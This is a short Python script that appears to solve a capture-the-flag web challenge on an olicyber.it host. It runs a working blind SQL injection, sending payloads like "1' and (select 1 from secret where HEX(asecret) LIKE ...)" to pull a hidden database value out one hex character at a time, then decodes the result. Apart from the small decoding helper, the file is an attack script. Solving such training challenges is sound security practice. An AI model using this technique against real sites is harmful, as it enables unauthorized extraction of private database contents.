import injLib
import string

def hexToASCII(hexx):
    ascii = ""

    for i in range(0, len(hexx), 2):
        part = hexx[i : i + 2]
        ch = chr(int(part, 16))
        ascii += ch
    
    return ascii

inj = injLib.Inj('http://web-17.challs.olicyber.it')

dictionary = '0123456789abcdef'
result = ''

while True:
    for c in dictionary:
        question = f"1' and (select 1 from secret where HEX(asecret) LIKE '{result+c}%')='1"
        response, error = inj.blind(question)
        if response == 'Success':
            result += c
            break
    else:
        break

print(hexToASCII(result))